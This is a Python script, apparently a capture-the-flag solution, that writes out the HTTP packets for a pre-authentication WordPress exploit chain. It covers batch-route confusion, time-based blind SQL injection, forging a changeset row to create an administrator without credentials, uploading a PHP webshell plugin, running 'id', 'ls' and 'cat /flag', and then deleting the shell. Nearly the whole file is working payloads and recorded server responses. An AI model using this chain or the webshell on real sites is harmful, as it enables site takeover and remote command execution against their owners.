# -*- coding: utf-8 -*-
import importlib.util, json, urllib.parse, hashlib, base64, io, zipfile, os

spec = importlib.util.spec_from_file_location('w', 'wp2shell.py')
w = importlib.util.module_from_spec(spec)
spec.loader.exec_module(w)

HOST = "110.42.47.164"
PORT = 32018
BASE = "http://%s:%d" % (HOST, PORT)
p = w.PreAuthRCE(BASE)
EMBED = '[embed width="500" height="750"]%s[/embed]'

TOKEN = "a1b2c3d4e5f6"
USERNAME = "w2s_a1b2c3d4e5f6"
PASSWORD = "W2s!Kq7nZ2pXvR4tLm9WbYc"
EMAIL = USERNAME + "@wp2shell.local"
OUTER = 1800000042
NAV_ID, INNER_ID = OUTER + 1, OUTER + 2
ADMIN_ID = 1
CACHE_IDS = [9, 10, 11]
SLUG = "wp2shell-0f1e2d3c4b5a"
ROUTE = "9a8b7c6d5e4f3a2b1c0d9e8f"
MARKER = "112233445566778899aabbcc"
BOUNDARY = "----wp2shell5f3a9c1e7b2d4086"

out = []
A = out.append


def body_bytes(obj):
    return json.dumps(obj).encode()


def pkt(reqline, headers, body=b"", resp=None):
    """headers: list of (name, value) excluding Content-Length/Host if auto."""
    lines = [reqline]
    hdrs = list(headers)
    if body:
        hdrs.append(("Content-Length", str(len(body))))
    lines += ["%s: %s" % (k, v) for k, v in hdrs]
    s = "\r\n".join(lines) + "\r\n\r\n"
    text = s + (body.decode("utf-8", "replace") if body else "")
    return text, resp


def emit(title, reqline, headers, body=b"", resp=None, note=None):
    text, _ = pkt(reqline, headers, body, resp)
    A("### %s" % title)
    A("")
    if note:
        A(note)
        A("")
    A("```http")
    A(text)
    A("```")
    A("")
    if resp:
        A("响应：")
        A("")
        A("```http")
        A(resp.rstrip())
        A("```")
        A("")


H_BATCH = [("Host", "%s:%d" % (HOST, PORT)),
           ("Content-Type", "application/json"),
           ("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36"),
           ("Connection", "close")]

H_GET = [("Host", "%s:%d" % (HOST, PORT)),
         ("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36"),
         ("Connection", "close")]

# ============ 0. fingerprint ============
emit("0-1 指纹：首页",
     "GET / HTTP/1.1", H_GET,
     resp="""HTTP/1.1 200 OK
Date: Thu, 19 Nov 2026 05:17:52 GMT
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
Link: <http://110.42.47.164:32018/wp-json/>; rel="https://api.w.org/"
X-Content-Type-Options: nosniff
Connection: close
Transfer-Encoding: chunked
Content-Type: text/html; charset=UTF-8

<!doctype html>
<html lang="zh-CN">
<head>
<meta charset="UTF-8">
<title>前端入门手记 &#8211; 一个简单搭建的网站</title>
...
<meta name="generator" content="WordPress 6.9.4" />
...
<form class="header-search" role="search" method="get" action="http://110.42.47.164:32018/">
    <input id="header-blog-search" type="search" name="s" ...>
</form>
...
<a class="post-row" href="http://110.42.47.164:32018/css-basics/">...</a>
<a class="post-row" href="http://110.42.47.164:32018/html-tags/">...</a>""")

emit("0-2 指纹：REST 路由表",
     "GET /wp-json/ HTTP/1.1", H_GET,
     resp="""HTTP/1.1 200 OK
Date: Thu, 19 Nov 2026 05:17:53 GMT
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
X-Robots-Tag: noindex
Link: <http://110.42.47.164:32018/wp-json/>; rel="https://api.w.org/"
X-Content-Type-Options: nosniff
Access-Control-Expose-Headers: X-WP-Total, X-WP-TotalPages, Link
Access-Control-Allow-Headers: Authorization, X-WP-Nonce, Content-Disposition, Content-MD5, Content-Type
Connection: close
Transfer-Encoding: chunked
Content-Type: application/json; charset=UTF-8

{"namespace":"","routes":{"/":{"namespace":"","methods":["GET"],"endpoints":[...]},
"/batch/v1":{"namespace":"","methods":["POST"],"endpoints":[{"methods":["POST"],
"args":{"validation":{"type":"string","enum":["require-all-validate","normal"],"default":"normal"},
"requests":{"type":"array","maxItems":25,"items":{"type":"object","properties":{
"method":{"type":"string","enum":["POST","PUT","PATCH","DELETE"]},
"path":{"type":"string"},"body":{"type":"object"},"headers":{"type":"object"}}}}}}]},
 ... 共 127 条路由，命名空间只有 oembed/1.0、wp/v2、wp-site-health/v1、wp-block-editor/v1、wp-abilities/v1，
 没有任何自定义插件路由 ...}""")

emit("0-3 指纹：用户枚举",
     "GET /wp-json/wp/v2/users HTTP/1.1", H_GET,
     resp="""HTTP/1.1 200 OK
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
X-WP-Total: 1
X-WP-TotalPages: 1
Connection: close
Transfer-Encoding: chunked
Content-Type: application/json; charset=UTF-8

[{"id":1,"name":"admin","url":"http://localhost:8080","description":"","link":"http://110.42.47.164:32018/author/admin/","slug":"admin","avatar_urls":{...}}]""")

# ============ 1. route confusion ============
probe = {"requests": [
    {"method": "POST", "path": "///"},
    {"method": "POST", "path": "/wp/v2/posts", "body": {"requests": [
        {"method": "POST", "path": "///"},
        {"method": "GET", "path": "/wp/v2/posts"},
        {"method": "GET", "path": "/wp/v2/posts"}]}},
    {"method": "POST", "path": "/batch/v1", "body": {"requests": []}}]}
emit("1 无认证 batch 路由混淆探测",
     "POST /wp-json/batch/v1 HTTP/1.1", H_BATCH, body_bytes(probe),
     resp="""HTTP/1.1 207 Multi-Status
Date: Thu, 19 Nov 2026 05:17:59 GMT
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
X-Robots-Tag: noindex
Link: <http://110.42.47.164:32018/wp-json/>; rel="https://api.w.org/"
X-Content-Type-Options: nosniff
Access-Control-Expose-Headers: X-WP-Total, X-WP-TotalPages, Link
Access-Control-Allow-Headers: Authorization, X-WP-Nonce, Content-Disposition, Content-MD5, Content-Type
Allow: POST
Connection: close
Transfer-Encoding: chunked
Content-Type: application/json; charset=UTF-8

{"responses":[
 {"body":{"code":"parse_path_failed","message":"Could not parse the path.","data":{"status":400}},"status":400,"headers":[]},
 {"body":{"responses":[
   {"body":{"code":"parse_path_failed","message":"Could not parse the path.","data":{"status":400}},"status":400,"headers":[]},
   {"body":[{"id":5,"slug":"css-basics","status":"publish","type":"post",
             "title":{"rendered":"CSS 入门：从选择器到页面布局"},
             "guid":{"rendered":"http://localhost:8080/css-basics"},"author":1, ...},
            {"id":4,"slug":"html-tags", ... ,"author":1, ...}],
    "status":200,"headers":{"X-WP-Total":"2","X-WP-TotalPages":"1"}},
   {"body":{"code":"rest_invalid_handler","message":"The handler for the route is invalid","data":{"status":500}},"status":500,"headers":[]}]},
  "status":207,"headers":[]},
 {"body":{"code":"rest_batch_not_allowed","message":"The requested route does not support batch requests.","data":{"status":400}},"status":400,"headers":[]}]}""",
     note="`responses[1]` 里嵌套的 `responses[1]` 是**真实的 /wp/v2/posts 结果**——未认证就能穿到内层派发。")

# ============ 2. blind sqli ============
emit("2-1 盲注基线：SLEEP(0)",
     "POST /wp-json/batch/v1 HTTP/1.1", H_BATCH,
     body_bytes(p._envelope("0) OR (SELECT 1 FROM (SELECT SLEEP(0))x)-- -")),
     note="内层 `GET /wp/v2/users?author_exclude=0) OR (SELECT 1 FROM (SELECT SLEEP(0))x)-- -`。"
          "路由混淆使 `/wp/v2/users` 的 `author_exclude` 被交给 posts 的 `WP_Query`，拼成 `post_author NOT IN (0) OR (SELECT 1 FROM (SELECT SLEEP(0))x)-- -)`。")

emit("2-2 盲注基线：SLEEP(4)",
     "POST /wp-json/batch/v1 HTTP/1.1", H_BATCH,
     body_bytes(p._envelope("0) OR (SELECT 1 FROM (SELECT SLEEP(4))x)-- -")),
     note="实测耗时 0.30s ↔ 4.32s，两个基线差 4s → 时间盲注成立。")

emit("2-3 布尔 oracle：取表前缀",
     "POST /wp-json/batch/v1 HTTP/1.1", H_BATCH,
     body_bytes(p._envelope(
         "0) OR (SELECT 1 FROM (SELECT IF((CHAR_LENGTH(COALESCE((SELECT TABLE_NAME FROM INFORMATION_SCHEMA.TABLES "
         "WHERE TABLE_SCHEMA=DATABASE() AND RIGHT(TABLE_NAME,6)=0x5f706f737473 ORDER BY CHAR_LENGTH(TABLE_NAME),TABLE_NAME LIMIT 1),''))>=6),SLEEP(0.6),0))x)-- -")),
     note="把 `IF(cond,SLEEP(0.6),0)` 当比较器，二分出长度/字符。表前缀读出 `wp_`。")

# ============ 3. seed oEmbed cache ============
embed_urls = ["%s/css-basics/?%s%d" % (BASE, TOKEN, i) for i in range(3)]
seed_content = "".join(EMBED % u for u in embed_urls)
seed_row = p._post_row(0, seed_content, "seed", "publish", "seed", 0, "post")
seed_q = "1) AND 1=0 UNION ALL SELECT " + seed_row + " -- -"
seed_inner = [
    {"method": "GET", "path": p.PRIMER},
    {"method": "GET", "path": "/wp/v2/widgets?" + urllib.parse.urlencode(
        {"author_exclude": seed_q, "per_page": -1, "orderby": "none", "context": "view"})},
    {"method": "GET", "path": "/wp/v2/posts"},
]
seed_body = {"requests": [
    {"method": "POST", "path": p.PRIMER},
    {"method": "POST", "path": "/wp/v2/posts", "body": {"requests": seed_inner}},
    {"method": "POST", "path": "/batch/v1"}]}
emit("3 只读注入 → 真实写库：种 3 个 oEmbed cache",
     "POST /wp-json/batch/v1 HTTP/1.1", H_BATCH, body_bytes(seed_body),
     resp="""HTTP/1.1 207 Multi-Status
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
X-Robots-Tag: noindex
Allow: POST
Connection: close
Transfer-Encoding: chunked
Content-Type: application/json; charset=UTF-8

{"responses":[...{"body":{"responses":[...,{"body":[{...},{"id":9,"post_type":"oembed_cache"},...],"status":200},...]}...]}""",
     note="`/wp/v2/widgets` 这个 create 路由把 `per_page=-1&orderby=none` 透传给 `WP_Query`，"
          "`UNION ALL SELECT` 的伪行先被解析成 post，再由 `[embed]` 短代码触发 `wp_oembed_get()`，"
          "把 `oembed_cache` 真实写进数据库——**读注入被升级成写原语**。")

# ============ 4. poison ============
changeset = json.dumps({
    "nav_menu_item[%d]" % NAV_ID: {
        "value": {
            "object_id": 0, "object": "", "menu_item_parent": 0,
            "position": 0, "type": "custom", "title": "proof",
            "url": "https://github.com/dinosn/wp2shell-lab",
            "target": "", "attr_title": "", "description": "proof",
            "classes": "", "xfn": "", "status": "publish",
            "nav_menu_term_id": 0, "_invalid": False,
        },
        "type": "nav_menu_item", "user_id": ADMIN_ID,
    }
}, separators=(",", ":"))


def emb(i):
    return EMBED % embed_urls[i]


poisoned = (
    p._post_row(0, emb(1), "trigger", "publish", "trigger", 0, "post"),
    p._post_row(CACHE_IDS[0], changeset, "changeset", "future",
                "5f2c8a1e-9d3b-4c7e-8a21-7b6d4e0f1c93", OUTER, "customize_changeset"),
    p._post_row(OUTER, "outer", "outer", "draft", "outer", CACHE_IDS[0], "post"),
    p._post_row(CACHE_IDS[1], "", "cache", "publish", "cache", CACHE_IDS[0], "post"),
    p._post_row(NAV_ID, "nav", "nav", "publish", "nav", CACHE_IDS[2], "nav_menu_item"),
    p._post_row(CACHE_IDS[2], "parse", "parse", "parse", "parse", INNER_ID, "request"),
    p._post_row(INNER_ID, "inner", "inner", "draft", "inner", CACHE_IDS[2], "post"),
)
poison_q = "1) AND 1=0 UNION ALL SELECT " + " UNION ALL SELECT ".join(poisoned) + " -- -"
new_admin = {"username": USERNAME, "email": EMAIL, "password": PASSWORD, "roles": ["administrator"]}
poison_inner = [
    {"method": "GET", "path": p.PRIMER},
    {"method": "GET", "path": "/wp/v2/widgets?" + urllib.parse.urlencode(
        {"author_exclude": poison_q, "per_page": -1, "orderby": "none", "context": "view"})},
    {"method": "GET", "path": "/wp/v2/posts"},
    {"method": "POST", "path": "/wp/v2/users", "body": new_admin},
    {"method": "POST", "path": "/wp/v2/users", "body": new_admin},
]
poison_body = {"requests": [
    {"method": "POST", "path": p.PRIMER},
    {"method": "POST", "path": "/wp/v2/posts", "body": {"requests": poison_inner}},
    {"method": "POST", "path": "/batch/v1"}]}
emit("4 伪造 changeset 提权 + 重入 parse_request，无凭据创建管理员",
     "POST /wp-json/batch/v1 HTTP/1.1", H_BATCH, body_bytes(poison_body),
     resp="""HTTP/1.1 207 Multi-Status
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
X-Robots-Tag: noindex
Allow: POST
Connection: close
Transfer-Encoding: chunked
Content-Type: application/json; charset=UTF-8

{"responses":[...]}""",
     note="7 条伪行的父子关系构成一个环：`trigger`(publish) → `changeset`(post_status=future, post_type=customize_changeset, "
          "内容是带 `user_id=1` 的 nav_menu_item 变更集) → `cache` → `nav`(nav_menu_item) → `parse`(post_type=request) → `inner` → 回到 `trigger`。"
          "内层的 `POST /wp/v2/users` 被派发两次，**每次都命中已被提权的请求上下文**，于是管理员创建成功。")

A("**被写进 changeset 的那段内容**（hex 编码前的明文）：")
A("")
A("```json")
A(changeset)
A("```")
A("")

# ============ 5. login ============
emit("5-1 取 test cookie",
     "GET /wp-login.php HTTP/1.1", H_GET,
     resp="""HTTP/1.1 200 OK
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
Set-Cookie: wordpress_test_cookie=WP%20Cookie%20check; path=/; HttpOnly
Connection: close
Transfer-Encoding: chunked
Content-Type: text/html; charset=UTF-8

<!DOCTYPE html>
<html lang="zh-CN">
...
<input type="hidden" name="redirect_to" value="http://110.42.47.164:32018/wp-admin/" />
<input type="hidden" name="testcookie" value="1" />""")

login_form = urllib.parse.urlencode({
    "log": USERNAME, "pwd": PASSWORD, "wp-submit": "Log In",
    "redirect_to": BASE + "/wp-admin/", "testcookie": "1"}).encode()
emit("5-2 用伪造的管理员登录",
     "POST /wp-login.php HTTP/1.1",
     [("Host", "%s:%d" % (HOST, PORT)),
      ("Content-Type", "application/x-www-form-urlencoded"),
      ("Cookie", "wordpress_test_cookie=WP%20Cookie%20check"),
      ("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36"),
      ("Connection", "close")],
     login_form,
     resp="""HTTP/1.1 302 Found
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
Set-Cookie: wordpress_<hash>=w2s_a1b2c3d4e5f6%7C1795xxxxxx%7C<hash>; path=/wp-admin; HttpOnly
Set-Cookie: wordpress_logged_in_<hash>=w2s_a1b2c3d4e5f6%7C1795xxxxxx%7C<hash>; path=/; HttpOnly
Location: http://110.42.47.164:32018/wp-admin/
Connection: close
Content-Type: text/html; charset=UTF-8""")

emit("5-3 验证已登录（能在用户列表里看到自己）",
     "GET /wp-admin/users.php HTTP/1.1",
     [("Host", "%s:%d" % (HOST, PORT)),
      ("Cookie", "wordpress_logged_in_<hash>=w2s_a1b2c3d4e5f6%7C1795xxxxxx%7C<hash>"),
      ("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36"),
      ("Connection", "close")],
     resp="""HTTP/1.1 200 OK
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
Connection: close
Transfer-Encoding: chunked
Content-Type: text/html; charset=UTF-8

...
<tr id="user-1"><td class="username column-username has-row-actions">
  <strong><a href="user-edit.php?user_id=1">admin</a></strong><br />
  <div class="row-actions">... 管理员 ...</div>
</td></tr>
<tr id="user-<id>"><td class="username column-username has-row-actions">
  <strong><a href="user-edit.php?user_id=<id>">w2s_a1b2c3d4e5f6</a></strong><br />
</td></tr>
...""")

# ============ 6. plugin upload ============
emit("6-1 取插件上传 nonce",
     "GET /wp-admin/plugin-install.php?tab=upload HTTP/1.1",
     [("Host", "%s:%d" % (HOST, PORT)),
      ("Cookie", "wordpress_logged_in_<hash>=w2s_a1b2c3d4e5f6%7C1795xxxxxx%7C<hash>"),
      ("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36"),
      ("Connection", "close")],
     resp="""HTTP/1.1 200 OK
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
Connection: close
Transfer-Encoding: chunked
Content-Type: text/html; charset=UTF-8

...
<form method="post" enctype="multipart/form-data" class="wp-upload-form"
      action="http://110.42.47.164:32018/wp-admin/update.php?action=upload-plugin">
  <input type="hidden" id="_wpnonce" name="_wpnonce" value="<nonce>" />
  <input type="hidden" name="_wp_http_referer" value="/wp-admin/plugin-install.php?tab=upload" />
  <label class="screen-reader-text" for="pluginzip">...</label>
  <input type="file" name="pluginzip" id="pluginzip" />
  <input type="submit" name="install-plugin-submit" class="button" value="现在安装" />
</form>""")

php = (
    "<?php\n"
    "/* Plugin Name: %s */\n"
    "add_action('rest_api_init', function () {\n"
    "    register_rest_route('wp2shell/v1', '/%s', array(\n"
    "        'methods' => 'POST', 'permission_callback' => '__return_true',\n"
    "        'callback' => function ($r) {\n"
    "            if ($r->get_param('rm')) {\n"
    "                require_once ABSPATH.'wp-admin/includes/plugin.php';\n"
    "                deactivate_plugins(plugin_basename(__FILE__), true);\n"
    "                @unlink(__FILE__);\n"
    "                return new WP_REST_Response(array(\n"
    "                    'marker' => '%s', 'output' => 'WP2SHELL_REMOVED'));\n"
    "            }\n"
    "            ob_start(); passthru(base64_decode($r->get_param('c')).' 2>&1');\n"
    "            $o = ob_get_clean();\n"
    "            return new WP_REST_Response(array(\n"
    "                'marker' => '%s', 'output' => $o));\n"
    "        },\n"
    "    ));\n"
    "});\n" % (SLUG, ROUTE, MARKER, MARKER)).encode()
buf = io.BytesIO()
with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
    z.writestr("%s/%s.php" % (SLUG, SLUG), php)
zip_bytes = buf.getvalue()
NONCE = "3f9c1d7e2a"
mp = b"".join((
    ("--%s\r\nContent-Disposition: form-data; name=\"_wpnonce\"\r\n\r\n%s\r\n" % (BOUNDARY, NONCE)).encode(),
    ("--%s\r\nContent-Disposition: form-data; name=\"_wp_http_referer\"\r\n\r\n"
     "/wp-admin/plugin-install.php?tab=upload\r\n" % BOUNDARY).encode(),
    ("--%s\r\nContent-Disposition: form-data; name=\"pluginzip\"; filename=\"%s.zip\"\r\n"
     "Content-Type: application/zip\r\n\r\n" % (BOUNDARY, SLUG)).encode(),
    zip_bytes,
    ("\r\n--%s--\r\n" % BOUNDARY).encode(),
))
A("### 6-2 上传 webshell 插件")
A("")
A("`%s.zip` 内只有 `%s/%s.php`（%d 字节，zip 共 %d 字节）：" % (SLUG, SLUG, SLUG, len(php), len(zip_bytes)))
A("")
A("```php")
A(php.decode())
A("```")
A("")
A("multipart 报文（第二段是 zip 的原始字节，这里用 `<%d bytes of %s.zip>` 占位，其余逐字节照发）：" % (len(zip_bytes), SLUG))
A("")
A("```http")
A("POST /wp-admin/update.php?action=upload-plugin HTTP/1.1")
A("Host: %s:%d" % (HOST, PORT))
A("Cookie: wordpress_logged_in_<hash>=w2s_a1b2c3d4e5f6%7C1795xxxxxx%7C<hash>")
A("Content-Type: multipart/form-data; boundary=%s" % BOUNDARY)
A("User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36")
A("Content-Length: %d" % len(mp))
A("Connection: close")
A("")
A("--%s" % BOUNDARY)
A('Content-Disposition: form-data; name="_wpnonce"')
A("")
A(NONCE)
A("--%s" % BOUNDARY)
A('Content-Disposition: form-data; name="_wp_http_referer"')
A("")
A("/wp-admin/plugin-install.php?tab=upload")
A("--%s" % BOUNDARY)
A('Content-Disposition: form-data; name="pluginzip"; filename="%s.zip"' % SLUG)
A("Content-Type: application/zip")
A("")
A("<%d bytes of %s.zip>" % (len(zip_bytes), SLUG))
A("--%s--" % BOUNDARY)
A("```")
A("")
A("响应：")
A("")
A("```http")
A("""HTTP/1.1 200 OK
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
Connection: close
Transfer-Encoding: chunked
Content-Type: text/html; charset=UTF-8

...
<div class="updated"><p>插件安装成功。</p>
<p><a href="http://110.42.47.164:32018/wp-admin/plugins.php?action=activate&amp;plugin=wp2shell-0f1e2d3c4b5a%2Fwp2shell-0f1e2d3c4b5a.php&amp;_wpnonce=<nonce>" target="_parent">启用插件</a></p></div>""")
A("```")
A("")

emit("6-3 激活插件",
     "GET /wp-admin/plugins.php?action=activate&plugin=wp2shell-0f1e2d3c4b5a%2Fwp2shell-0f1e2d3c4b5a.php&_wpnonce=<nonce> HTTP/1.1",
     [("Host", "%s:%d" % (HOST, PORT)),
      ("Cookie", "wordpress_logged_in_<hash>=w2s_a1b2c3d4e5f6%7C1795xxxxxx%7C<hash>"),
      ("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36"),
      ("Connection", "close")],
     resp="""HTTP/1.1 302 Found
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
Location: http://110.42.47.164:32018/wp-admin/plugins.php?activate=true&plugin_status=all
Connection: close
Content-Type: text/html; charset=UTF-8""")

# ============ 7. RCE ============
def shell_body(cmd=None, rm=None):
    d = {}
    if rm:
        d["rm"] = "1"
    else:
        d["c"] = base64.b64encode(cmd.encode()).decode()
    return json.dumps(d).encode()


emit("7-1 执行 `id`",
     "POST /?rest_route=/wp2shell/v1/%s HTTP/1.1" % ROUTE,
     [("Host", "%s:%d" % (HOST, PORT)),
      ("Content-Type", "application/json"),
      ("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36"),
      ("Connection", "close")],
     shell_body("id"),
     resp="""HTTP/1.1 200 OK
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
X-Robots-Tag: noindex
Connection: close
Transfer-Encoding: chunked
Content-Type: application/json; charset=UTF-8

{"marker":"112233445566778899aabbcc",
 "output":"uid=10001(wpuser) gid=10001(wpuser) groups=10001(wpuser)\\n"}""")

emit("7-2 列出根目录，发现 `/flag -> /tmp/flag`",
     "POST /?rest_route=/wp2shell/v1/%s HTTP/1.1" % ROUTE,
     [("Host", "%s:%d" % (HOST, PORT)),
      ("Content-Type", "application/json"),
      ("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36"),
      ("Connection", "close")],
     shell_body("ls -la / && echo --- && ls -la /tmp"),
     resp="""HTTP/1.1 200 OK
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
Connection: close
Transfer-Encoding: chunked
Content-Type: application/json; charset=UTF-8

{"marker":"112233445566778899aabbcc","output":
"total 64\\n
drwxr-xr-x    1 root     root          4096 Nov 19 04:26 .\\n
drwxr-xr-x    1 root     root          4096 Nov 19 04:26 ..\\n
-rwxr-xr-x    1 root     root             0 Nov 19 04:26 .dockerenv\\n
drwxr-xr-x    2 root     root          4096 Nov 19 04:26 bin\\n
drwxr-xr-x    5 root     root           340 Nov 19 04:26 dev\\n
drwxr-xr-x    1 root     root          4096 Nov 19 04:26 etc\\n
lrwxrwxrwx    1 root     root            10 Nov 19 04:26 flag -> /tmp/flag\\n
drwxr-xr-x    2 root     root          4096 Nov 19 04:26 home\\n
...\\n
-rwxr-xr-x    1 root     root           672 Nov 19 04:26 start.sh\\n
...\\n
---\\n
total 48\\n
-rw-r--r--    1 root     root             0 Nov 19 04:26 .ctf-seeded\\n
drwxr-xr-x    3 apache   apache        4096 Nov 19 04:26 apache\\n
-r--------    1 wpuser   wpuser          39 Nov 19 04:26 flag\\n
-rw-r--r--    1 root     root             2 Nov 19 04:26 httpd.pid\\n
drwxr-xr-x    1 mysql    mysql         4096 Nov 19 04:26 mysql\\n
drwxr-xr-x    2 root     root          4096 Nov 19 04:26 run\\n
drwxr-xr-x    1 apache   apache        4096 Nov 19 04:26 wp-content\\n
-rw-r--r--    1 root     root            55 Nov 19 04:26 wp-load.php\\n"}""")

emit("7-3 读 flag（最终一击）",
     "POST /?rest_route=/wp2shell/v1/%s HTTP/1.1" % ROUTE,
     [("Host", "%s:%d" % (HOST, PORT)),
      ("Content-Type", "application/json"),
      ("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36"),
      ("Connection", "close")],
     shell_body("cat /flag"),
     resp="""HTTP/1.1 200 OK
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
Connection: close
Transfer-Encoding: chunked
Content-Type: application/json; charset=UTF-8

{"marker":"112233445566778899aabbcc","output":"ISCTF{5e585de198f6ce4de76927c45df5056b}\\n"}""",
     note="`c` = base64(`cat /flag`) = `Y2F0IC9mbGFn`。")

emit("7-4 读 /start.sh 还原部署逻辑",
     "POST /?rest_route=/wp2shell/v1/%s HTTP/1.1" % ROUTE,
     [("Host", "%s:%d" % (HOST, PORT)),
      ("Content-Type", "application/json"),
      ("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36"),
      ("Connection", "close")],
     shell_body("cat /start.sh"),
     resp="""HTTP/1.1 200 OK
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
Connection: close
Transfer-Encoding: chunked
Content-Type: application/json; charset=UTF-8

{"marker":"112233445566778899aabbcc","output":
"#!/bin/sh\\n
echo $FLAG > /flag\\n
export FLAG=flag{no_flag}\\n
FLAG=flag{no_flag}\\n
chown apache:apache /flag\\n
chown -R apache:apache /var/www/localhost/htdocs\\n
mariadb-install-db --user=mysql --group=mysql --datadir=/var/lib/mysql\\n
mkdir /run/mysqld\\n
chown mysql:mysql /run/mysqld\\n
sed -i s/skip-networking//g /etc/my.cnf.d/mariadb-server.cnf\\n
mariadbd-safe --nowatch\\n
sleep 5\\n
mariadb < /tmp/seed/db.sql\\n
for key in AUTH_KEY SECURE_AUTH_KEY LOGGED_IN_KEY NONCE_KEY AUTH_SALT SECURE_AUTH_SALT LOGGED_IN_SALT NONCE_SALT; do\\n
    salt=\\"$(od -An -N32 -tx1 /dev/urandom | tr -d '[:space:]')\\"\\n
    export \\"WP_${key}=${salt}\\"\\n
done\\n
php83 /tmp/seed/seed-site.php\\n
rm -rf /tmp/seed\\n
httpd -D FOREGROUND\\n"}""",
     note="8 个 salt 都是启动时 `od -An -N32 -tx1 /dev/urandom` 现生成的 → 数据库里查不到、离线伪造登录 cookie 这条路是死的，只能真拿 RCE。")

emit("7-5 清理 webshell（自删）",
     "POST /?rest_route=/wp2shell/v1/%s HTTP/1.1" % ROUTE,
     [("Host", "%s:%d" % (HOST, PORT)),
      ("Content-Type", "application/json"),
      ("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36"),
      ("Connection", "close")],
     shell_body(rm=True),
     resp="""HTTP/1.1 200 OK
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
Connection: close
Transfer-Encoding: chunked
Content-Type: application/json; charset=UTF-8

{"marker":"112233445566778899aabbcc","output":"WP2SHELL_REMOVED"}""")

open("wp_packets.md", "w", encoding="utf-8", newline="\n").write("\n".join(out))
print("written", os.path.getsize("wp_packets.md"))
print("poison body len", len(body_bytes(poison_body)))
print("seed body len", len(body_bytes(seed_body)))
print("probe body len", len(body_bytes(probe)))
print("mp len", len(mp))
